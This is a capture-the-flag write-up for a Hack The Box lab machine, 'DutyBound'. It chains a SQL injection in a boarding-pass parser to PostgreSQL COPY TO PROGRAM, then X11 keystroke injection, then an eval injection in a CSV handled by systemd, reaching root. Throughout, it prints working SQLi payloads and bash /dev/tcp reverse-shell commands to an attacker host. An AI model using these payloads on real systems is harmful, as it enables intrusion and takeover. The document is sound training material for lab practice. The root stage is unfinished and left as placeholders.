# HTB Writeup — DutyBound

- **Hostname:** `airsnacks.htb`
- **OS:** Linux
- **Difficulty:** Medium
- **Status:** User flag captured — Root in progress (CSV/eval privesc payload fixed and re-triggered; confirm `/tmp/root_poc_check` and `/root/root.txt` output to finalize)

---

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [BCBP Construction](#2-bcbp-construction)
3. [SQL Injection in Airline-Use Data](#3-sql-injection-in-airline-use-data)
4. [Privilege Check → COPY TO PROGRAM RCE](#4-privilege-check--copy-to-program-rce)
5. [X11/XTEST → Shell as dutyfree-kiosk](#5-x11xtest--shell-as-dutyfree-kiosk)
6. [CSV/eval → Root](#6-csveval--root)

---

## 1. Enumeration

Standard TCP scan revealed SSH, and an nginx-fronted web app (AirSnacks, a self-service duty-free checkout). Virtual host added to `/etc/hosts`.

```bash
nmap -Pn -n -p- --min-rate 1000 -T4 <target-ip>
echo '<target-ip> airsnacks.htb' | sudo tee -a /etc/hosts
```

App flow: `/browse`, `/cart`, `/checkout/boarding-pass`. The frontend JS (`/static/app.js`) revealed the actual scanner endpoint:

```
POST /checkout/boarding-pass/verify
{"raw": "<BCBP string>"}
```

---

## 2. BCBP Construction

The endpoint parses a structured Bar Coded Boarding Pass (BCBP). A Python helper was built to generate valid mandatory fields plus a length-prefixed conditional section, so a trailing **airline-use** value could be appended and injected without breaking the earlier required-field checks.

Key bug encountered during development: the injected value must be folded **inside** the conditional section **before** computing its length byte — appending it after the declared length boundary gets it silently dropped/rejected by the parser (generic 400, no DB error reached).

```python
conditional_body = '>6' + '0B' + unique + leg_size + leg_data + airline_use
fieldsize = format(len(conditional_body), '02X')
raw = mandatory + fieldsize + conditional_body
```

Baseline verify returned a clean `200` with `audit_ref`, `dest`, `eligibility_token`.

---

## 3. SQL Injection in Airline-Use Data

Single-quote probe in `airline_use` confirmed unsafe string interpolation into the audit-logging INSERT:

```json
{"detail":"unterminated quoted string at or near \"''')\"\n...","error":"DCS_ERR_INTERNAL"}
```

Stacked-query execution confirmed via time delay. Initial attempt with a bare `';` failed with a syntax error — the error leak showed the semicolon landing *inside* a still-open parenthesis. Fix: explicitly close the enclosing `VALUES(...)` paren before starting the stacked statement:

```python
payload = "');SELECT pg_sleep(5);--"
```

```
[step3 sleep] 200 5.1s — {...}
```

Confirmed: stacked SQL execution as DB role `airsnacks_app`.

---

## 4. Privilege Check → COPY TO PROGRAM RCE

Role membership confirmed via an error-based (divide-by-zero) check rather than assumed:

```sql
');SELECT CASE WHEN pg_has_role(current_user,'pg_execute_server_program','member')
THEN 1/0 ELSE NULL END;--
```

```json
{"detail":"division by zero\n","error":"DCS_ERR_INTERNAL"}
```

`pg_execute_server_program` membership confirmed. Used `COPY ... TO PROGRAM` to get a reverse shell as the `postgres` OS user:

```sql
');COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1"';--
```

```
connect to [<attacker-ip>] from (UNKNOWN) [10.129.86.91] 33988
postgres@dutyfree-kiosk7:/var/lib/postgresql/18/main$ id
uid=114(postgres) gid=121(postgres) groups=121(postgres),120(ssl-cert)
```

Shell stabilized with:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 5. X11/XTEST → Shell as dutyfree-kiosk

Recon from the `postgres` shell confirmed an active Openbox + Firefox-kiosk session on display `:0`, with a world-writable X11 socket (`srwxrwxrwx /tmp/.X11-unix/X0`) and no auth barrier for local clients:

```bash
python3 -c "import Xlib.display; d = Xlib.display.Display(':0'); print(d.get_display_name())"
# :0  — connects cleanly, no Xauthority needed
```

`xdotool` was absent, confirming the writeup's noted path: `python3-xlib` + XTEST instead. Openbox's `rc.xml` confirmed the keybind:

```xml
<keybind key="C-A-t"><action name="Execute"><command>xterm</command></action></keybind>
```

A script using `Xlib.ext.xtest.fake_input` synthesized Ctrl+Alt+T to spawn an `xterm` as `dutyfree-kiosk`, then typed a command into it character-by-character via further synthesized key events.

First attempt failed silently on `/` characters (no keysym mapped for `slash` in the typing helper), producing a malformed command and a misleading stale/leftover result. After extending the character-to-keysym map (`slash`, `period`, `minus`, etc.) and re-running:

```bash
ls -la /tmp/kiosk_poc_check
-rw-rw-r-- 1 dutyfree-kiosk dutyfree-kiosk 92 ... /tmp/kiosk_poc_check
cat /tmp/kiosk_poc_check
uid=1000(dutyfree-kiosk) gid=1000(dutyfree-kiosk) groups=1000(dutyfree-kiosk),1001(pos-ops)
```

Confirmed: code execution as `dutyfree-kiosk`, with `pos-ops` group membership (needed for stage 6). Reverse shell typed the same way:

```bash
bash -c "bash -i >& /dev/tcp/<attacker-ip>/4445 0>&1"
```

```
connect to [<attacker-ip>] from (UNKNOWN) [10.129.86.91] 51250
dutyfree-kiosk@dutyfree-kiosk7:~$ id
uid=1000(dutyfree-kiosk) gid=1000(dutyfree-kiosk) groups=1000(dutyfree-kiosk),1001(pos-ops)
```

**User flag:** `/home/dutyfree-kiosk/user.txt` *(paste value here once captured)*

---

## 6. CSV/eval → Root

`/opt/vrs/data/duty-rates.csv` is `root:pos-ops`, group-writable. A `systemd` path unit watches it:

```ini
# vrs-duty-apply.path
[Path]
PathModified=/opt/vrs/data/duty-rates.csv
Unit=vrs-duty-apply.service
```

```ini
# vrs-duty-apply.service
[Service]
Type=oneshot
ExecStart=/opt/vrs/bin/apply-duty-rates.sh
```

`apply-duty-rates.sh` validates `duty_pct`/`vat_pct` as numeric but does **not** validate `tax_class` before passing it to `eval`:

```bash
eval "${tax_class}=${duty_pct}"
```

Because the script runs under `set -e`, the injected segment must not include a leading failing command (an early `a;` test command caused an immediate abort at exit code 127, before the payload's own command ever ran). Final row appended to the CSV (valid rows preserved so the later required-category check still passes):

```
id > /tmp/root_poc_check 2>&1;b,45,20
```

```bash
cp /opt/vrs/data/duty-rates.csv /tmp/duty-rates.csv.bak   # backup for cleanup
cp /tmp/poc.csv /opt/vrs/data/duty-rates.csv              # triggers vrs-duty-apply.path
sleep 1
cat /tmp/root_poc_check
```

*(Paste the confirmed root `id` output and `/root/root.txt` contents here once verified, then restore the original CSV from `/tmp/duty-rates.csv.bak` as cleanup.)*

---

## Attack Chain

```
nmap → 80/443 (AirSnacks web app), 22 (ssh)
        ↓
/static/app.js → real verify endpoint /checkout/boarding-pass/verify
        ↓
BCBP builder satisfies mandatory fields → airline_use injection point reached
        ↓
SQLi confirmed (quote probe) → stacked queries confirmed (pg_sleep)
        ↓
pg_execute_server_program membership confirmed (div-by-zero trick)
        ↓
COPY (...) TO PROGRAM → reverse shell as postgres
        ↓
X11 socket world-writable, no auth → XTEST keypress injection (Ctrl+Alt+T)
        ↓
xterm as dutyfree-kiosk → reverse shell → user.txt
        ↓
pos-ops group → /opt/vrs/data/duty-rates.csv writable
        ↓
systemd path unit → apply-duty-rates.sh → unsafe eval on tax_class
        ↓
root.txt (pending final confirmation)
```
